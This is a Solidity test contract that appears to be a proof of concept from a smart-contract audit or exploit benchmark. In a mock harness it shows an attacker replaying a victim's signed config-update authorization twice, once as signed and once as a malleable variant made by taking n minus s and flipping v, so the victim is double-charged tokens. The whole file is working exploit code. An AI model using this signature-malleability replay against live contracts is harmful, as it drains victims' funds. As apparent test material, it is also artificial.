// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_268_L10_r1 is ExhibitHarness {
    address victim;
    address attacker;
    uint256 constant CREATE_COST = 100e18;
    uint256 constant UPDATE_COST = 10e18;

    function _setup() private {
        victim = vm.addr(0xA11CE);
        attacker = vm.addr(0xB0B);
        _attacker(attacker);
        _victim(victim);
        _protocol(address(blueprint));
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), CREATE_COST);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), UPDATE_COST);

        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);

        // victim creates an agent (normal use, pays create cost)
        vm.prank(victim);
        blueprint.createAgentWithToken(
            projectId, "proposal", dummyAddress, "https://server", address(mockToken)
        );
    }

    function exploit() internal override {
        _setup();

        bytes32 requestID = blueprint.getLatestDeploymentRequestID(victim);

        // victim signs a config update authorization
        bytes32 digest =
            blueprint.getRequestDeploymentDigest(projectId, "updatedConfig", "app.crestal.network");
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(0xA11CE, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        // malleable alternate encoding: flip s and v
        bytes32 n = 0xFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFEBAAEDCE6AF48A03BBFD25E8CD0364141;
        bytes32 s2 = n - s;
        uint8 v2 = v == 27 ? 28 : 27;
        bytes memory sig2 = abi.encodePacked(r, s2, v2);

        // sanity: both recover to victim
        assertTrue(blueprint.getSignerAddress(digest, sig) == victim, "orig sig bad");
        assertTrue(blueprint.getSignerAddress(digest, sig2) == victim, "alt sig bad");

        uint256 balBefore = mockToken.balanceOf(victim);

        // attacker replays the original signature
        vm.prank(attacker);
        blueprint.updateWorkerDeploymentConfigWithSig(
            address(mockToken), projectId, requestID, "updatedConfig", sig
        );

        // attacker replays the malleable variant of the same signature
        vm.prank(attacker);
        blueprint.updateWorkerDeploymentConfigWithSig(
            address(mockToken), projectId, requestID, "updatedConfig", sig2
        );

        uint256 drained = balBefore - mockToken.balanceOf(victim);
        // victim was charged twice for a single signed authorization
        assertGe(drained, 2 * UPDATE_COST, "replay did not double-charge victim");
    }
}
